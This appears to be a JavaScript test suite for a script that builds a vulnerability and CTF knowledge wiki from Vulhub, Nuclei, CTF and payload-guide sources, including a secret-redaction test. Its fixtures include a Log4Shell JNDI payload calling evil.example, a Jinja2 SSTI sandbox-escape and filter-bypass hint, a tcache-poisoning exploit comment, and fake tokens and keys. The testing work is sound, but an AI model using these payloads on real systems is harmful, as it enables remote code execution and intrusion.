import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import { access, mkdir, mkdtemp, readFile, rm, writeFile } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { it } from 'node:test';
import { fileURLToPath } from 'node:url';
import { promisify } from 'node:util';
import { prepareCorpus, sanitizeCorpusText } from '../scripts/prepare-wiki-corpus.mjs';

const execFileAsync = promisify(execFile);
const here = path.dirname(fileURLToPath(import.meta.url));
const repo = path.resolve(here, '..');
const wikiPluginPath = path.resolve(repo, '..', 'saturn-plugin-knowledge-wiki', 'plugin', 'index.mjs');

it('provides assets/vuln-wiki-schema.md as a strict superset of ctf-wiki-schema.md and passes wiki_init', async () => {
  const vulnSchemaPath = path.join(repo, 'assets', 'vuln-wiki-schema.md');
  const ctfSchemaPath = path.join(repo, 'assets', 'ctf-wiki-schema.md');
  const [vulnText, ctfText] = await Promise.all([
    readFile(vulnSchemaPath, 'utf8'),
    readFile(ctfSchemaPath, 'utf8'),
  ]);
  assert.ok(!vulnText.includes('\r\n'), 'assets/vuln-wiki-schema.md must use LF');

  const parseList = (text, key) => {
    const m = new RegExp(`^${key}:\\s*\\[([^\\]]+)\\]`, 'm').exec(text);
    assert.ok(m, `Missing ${key} list`);
    return m[1].split(',').map((s) => s.trim()).filter(Boolean);
  };

  for (const key of ['entityTypes', 'tagTaxonomy', 'relationTypes']) {
    const ctfItems = parseList(ctfText, key);
    const vulnItems = new Set(parseList(vulnText, key));
    for (const item of ctfItems) {
      assert.ok(vulnItems.has(item), `vuln-wiki-schema.md must preserve ${key} item "${item}" from ctf-wiki-schema.md`);
    }
  }
  for (const extraType of ['cve-advisory', 'exploit-chain', 'defense-rule']) {
    assert.ok(parseList(vulnText, 'entityTypes').includes(extraType), `Missing entityType ${extraType}`);
  }

  const hasWiki = await access(wikiPluginPath).then(() => true).catch(() => false);
  if (hasWiki) {
    const tmpDir = await mkdtemp(path.join(os.tmpdir(), 'vuln-wiki-schema-'));
    try {
      const { stdout } = await execFileAsync(
        process.execPath,
        [wikiPluginPath, 'wiki_init', JSON.stringify({ schemaTemplatePath: vulnSchemaPath })],
        { cwd: tmpDir },
      );
      const parsed = JSON.parse(stdout);
      assert.equal(parsed.initialized, true);
    } finally {
      await rm(tmpDir, { recursive: true, force: true });
    }
  }
});

it('sanitizeCorpusText redacts flags, cloud keys, tokens, PEM keys, and internal endpoints', () => {
  const sample = [
    'flag{super_secret_ctf_flag_123}',
    'D3CTF{another_competition_flag}',
    'Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.signaturevalue123',
    'AWS=AKIAIOSFODNN7EXAMPLE',
    'GH=ghp_1234567890abcdefghijklmnopqrstuvwxyz1234',
    '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA...\n-----END RSA PRIVATE KEY-----',
    'nc 10.12.34.56:1337',
  ].join('\n');

  const { text, redactions } = sanitizeCorpusText(sample);
  assert.ok(!text.includes('super_secret_ctf_flag_123'));
  assert.ok(!text.includes('another_competition_flag'));
  assert.ok(!text.includes('AKIAIOSFODNN7EXAMPLE'));
  assert.ok(!text.includes('ghp_1234567890'));
  assert.ok(!text.includes('BEGIN RSA PRIVATE KEY'));
  assert.ok(!text.includes('10.12.34.56:1337'));
  assert.ok(Object.keys(redactions).length >= 5);
});

it('prepares multi-source CVE/PoC + CTF/WP corpora and feeds parallel batches into knowledge-wiki', async () => {
  const work = await mkdtemp(path.join(os.tmpdir(), 'wiki-corpus-e2e-'));
  try {
    // 1. Mock Vulhub repo (valid CVE referencing an older CVE + base/ scaffold + tiny stub)
    const vulhubDir = path.join(work, 'sources', 'vulhub');
    await mkdir(path.join(vulhubDir, 'log4j', 'CVE-2021-44228'), { recursive: true });
    await writeFile(
      path.join(vulhubDir, 'log4j', 'CVE-2021-44228', 'README.md'),
      '# Apache Log4j2 JNDI RCE (CVE-2021-44228)\n\nCompared to earlier CVE-2017-5638, send `${jndi:ldap://evil.example/a}` via `X-Api-Version` header.\nToken: Bearer secret_token_1234567890\n',
      'utf8',
    );
    await writeFile(
      path.join(vulhubDir, 'log4j', 'CVE-2021-44228', 'docker-compose.yml'),
      'services:\n  solr:\n    image: vulhub/solr:8.11.0\n    ports:\n      - "8983:8983"\n',
      'utf8',
    );
    await writeFile(
      path.join(vulhubDir, 'log4j', 'CVE-2021-44228', 'fake.bin'),
      Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0x00, 0x01, 0x02]),
    );
    // Vulhub base/ scaffold should be skipped
    await mkdir(path.join(vulhubDir, 'base', 'weblogic-12'), { recursive: true });
    await writeFile(path.join(vulhubDir, 'base', 'weblogic-12', 'README.md'), '# Base image only\n'.repeat(20), 'utf8');
    // Vulhub tiny redirect stub without compose should be skipped
    await mkdir(path.join(vulhubDir, 'gitlist', '0.6.0-rce'), { recursive: true });
    await writeFile(path.join(vulhubDir, 'gitlist', '0.6.0-rce', 'README.md'), 'Moved to CVE-2018-1000533\n', 'utf8');

    // 2. Mock Nuclei templates
    const nucleiDir = path.join(work, 'sources', 'nuclei-cves');
    await mkdir(path.join(nucleiDir, '2024'), { recursive: true });
    await mkdir(path.join(nucleiDir, '2020'), { recursive: true });
    await writeFile(
      path.join(nucleiDir, '2024', 'CVE-2024-21626.yaml'),
      [
        'id: CVE-2024-21626',
        'info:',
        '  name: runc Container Breakout via Leaked File Descriptor',
        '  severity: high',
        '  tags: cve,cve2024,runc,container,privesc',
        '  classification:',
        '    cve-id: CVE-2024-21626',
        '    cwe-id: CWE-668',
        '  description: |',
        '    runc <= 1.1.11 leaks internal file descriptors into container processes.',
      ].join('\n'),
      'utf8',
    );
    await writeFile(
      path.join(nucleiDir, '2020', 'CVE-2020-0001.yaml'),
      'id: CVE-2020-0001\ninfo:\n  name: Old CVE should be filtered by --since 2021\n',
      'utf8',
    );

    // 3. Mock CTF repo (challenge with README + solution/solve.py + scaffold lib/, plus banner-only challenge + category README)
    const ctfDir = path.join(work, 'sources', 'sekaictf-2025');
    await mkdir(path.join(ctfDir, 'pwn', 'heap-note', 'solution'), { recursive: true });
    await mkdir(path.join(ctfDir, 'pwn', 'heap-note', 'solution', 'lib', 'forge-ctf'), { recursive: true });
    await writeFile(path.join(ctfDir, 'README.md'), '# SekaiCTF 2025 Root Overview\n', 'utf8');
    await writeFile(path.join(ctfDir, 'pwn', 'README.md'), '# Pwn Category Index\n', 'utf8');
    await writeFile(
      path.join(ctfDir, 'pwn', 'heap-note', 'README.md'),
      '# heap-note\n\nTrigger tcache poisoning after leaking glibc 2.39 base. Obtained SEKAI{test_flag_redacted_123} on 192.168.10.5:9001.\n',
      'utf8',
    );
    await writeFile(
      path.join(ctfDir, 'pwn', 'heap-note', 'solution', 'solve.py'),
      'from pwn import *\n# poison tcache fd using safe-linking mangling (addr ^ (pos >> 12)) and allocate over stdout struct to leak libc and gain arbitrary write.\n',
      'utf8',
    );
    await writeFile(
      path.join(ctfDir, 'pwn', 'heap-note', 'solution', 'lib', 'forge-ctf', 'README.md'),
      '# vendored scaffold should be skipped\n',
      'utf8',
    );
    await writeFile(
      path.join(ctfDir, 'pwn', 'heap-note', 'chall'),
      Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0x00, 0x00]),
    );
    await mkdir(path.join(ctfDir, 'reverse', 'no-wp-chall'), { recursive: true });
    await writeFile(path.join(ctfDir, 'reverse', 'no-wp-chall', 'README.md'), '# Banner only: 100 pts, author Alice\n', 'utf8');
    await writeFile(path.join(ctfDir, 'reverse', 'no-wp-chall', 'chall.c'), 'int main(){return 0;}\n', 'utf8');

    // 4. Mock Guide repo
    const guideDir = path.join(work, 'sources', 'PayloadsAllTheThings');
    await mkdir(path.join(guideDir, 'SSTI'), { recursive: true });
    await writeFile(
      path.join(guideDir, 'SSTI', 'Jinja2.md'),
      `${'# Jinja2 SSTI\n\n'.repeat(1)}Use \`cycler.__init__.__globals__.os.popen\` when \`__builtins__\` is restricted in Jinja2 sandboxed templates. Always verify filter bypasses using \`attr()\` and hex-encoded strings to evade quote and underscore blacklists.\n`,
      'utf8',
    );

    const wikiRoot = path.join(work, 'workspace', '.saturn-wiki');
    const result = await prepareCorpus({
      sources: [
        { dir: vulhubDir, profile: 'auto' },
        { dir: nucleiDir, profile: 'nuclei', trust: 'primary' },
        { dir: ctfDir, profile: 'ctf', trust: 'primary' },
        { dir: guideDir, profile: 'guide', trust: 'secondary' },
      ],
      outDir: wikiRoot,
      sinceYear: 2021,
      waveSize: 2,
    });

    assert.equal(result.stats.documentsWritten, 4);
    assert.equal(result.stats.skipped.filteredYear, 1);
    assert.equal(result.stats.skipped.noWriteup, 1);
    assert.ok(result.stats.skipped.binaryOrIgnored >= 1);
    assert.equal(result.batchPlan.parallelBatches, 4);
    assert.equal(result.batchPlan.serialBatches, 0);
    assert.equal(result.waves, 2);

    const intakeJson = JSON.parse(await readFile(path.join(wikiRoot, '_intake', 'batches-input.json'), 'utf8'));
    assert.equal(Object.keys(intakeJson.entities_by_path).length, 4);
    // Ensure path CVE-2021-44228 won over body-referenced older CVE-2017-5638!
    assert.deepEqual(intakeJson.entities_by_path['raw/primary/vulhub/log4j-cve-2021-44228.md'], ['cve-2021-44228']);
    const wavePrompt = await readFile(path.join(wikiRoot, '_intake', 'wave-01-prompt.md'), 'utf8');
    assert.ok(wavePrompt.includes('concurrency: 12'));
    assert.ok(wavePrompt.includes('wiki_prepare_batches'));
    assert.ok(wavePrompt.includes('正文统一中文'));
    assert.ok(wavePrompt.includes('wiki_list_staging({ summary_only: true })'));
    assert.ok(wavePrompt.includes('禁止为了凑单行号反复分段调用 `wiki_trace`'));

    // Verify --max-per-source caps documents per source cleanly
    const cappedRoot = path.join(work, 'capped-wiki');
    await mkdir(path.join(vulhubDir, 'nginx', 'CVE-2024-99999'), { recursive: true });
    await writeFile(
      path.join(vulhubDir, 'nginx', 'CVE-2024-99999', 'README.md'),
      '# Nginx test CVE-2024-99999\n\nMinimal test reproduction note for per-source capping.\n',
      'utf8',
    );
    await writeFile(
      path.join(vulhubDir, 'nginx', 'CVE-2024-99999', 'docker-compose.yml'),
      'services:\n  web:\n    image: vulhub/nginx:1.25\n',
      'utf8',
    );
    const capped = await prepareCorpus({
      sources: [
        { dir: vulhubDir, profile: 'vulhub', trust: 'primary' },
        { dir: nucleiDir, profile: 'nuclei', trust: 'primary' },
      ],
      outDir: cappedRoot,
      sinceYear: 2021,
      maxPerSource: 1,
    });
    assert.equal(capped.stats.documentsWritten, 2);
    assert.equal(capped.stats.bySource.vulhub, 1);
    assert.equal(capped.stats.skipped.perSourceCap, 1);

    // Ensure secrets were removed from emitted raw files
    for (const rel of Object.keys(intakeJson.entities_by_path)) {
      const content = await readFile(path.join(wikiRoot, ...rel.split('/')), 'utf8');
      assert.ok(!content.includes('\r\n'), `${rel} must use LF`);
      assert.ok(!content.includes('SEKAI{test_flag_redacted_123}'));
      assert.ok(!content.includes('secret_token_1234567890'));
      assert.ok(!content.includes('192.168.10.5:9001'));
    }

    // End-to-end check against real saturn-plugin-knowledge-wiki
    const hasWiki = await access(wikiPluginPath).then(() => true).catch(() => false);
    if (hasWiki) {
      const workspaceDir = path.join(work, 'workspace');
      const vulnSchemaPath = path.join(repo, 'assets', 'vuln-wiki-schema.md');
      await execFileAsync(
        process.execPath,
        [wikiPluginPath, 'wiki_init', JSON.stringify({ schemaTemplatePath: vulnSchemaPath })],
        { cwd: workspaceDir },
      );
      const { stdout } = await execFileAsync(
        process.execPath,
        [
          wikiPluginPath,
          'wiki_prepare_batches',
          JSON.stringify({
            entities_by_path: intakeJson.entities_by_path,
            trust_by_path: intakeJson.trust_by_path,
          }),
        ],
        { cwd: workspaceDir },
      );
      const batchesResult = JSON.parse(stdout);
      assert.equal(batchesResult.skipped.length, 0, `Unexpected skipped files: ${JSON.stringify(batchesResult.skipped)}`);
      assert.equal(batchesResult.batches.length, 4);
      assert.ok(batchesResult.batches.every((b) => b.parallel === true), 'All preprocessed batches should be parallel');
    }
  } finally {
    await rm(work, { recursive: true, force: true });
  }
});
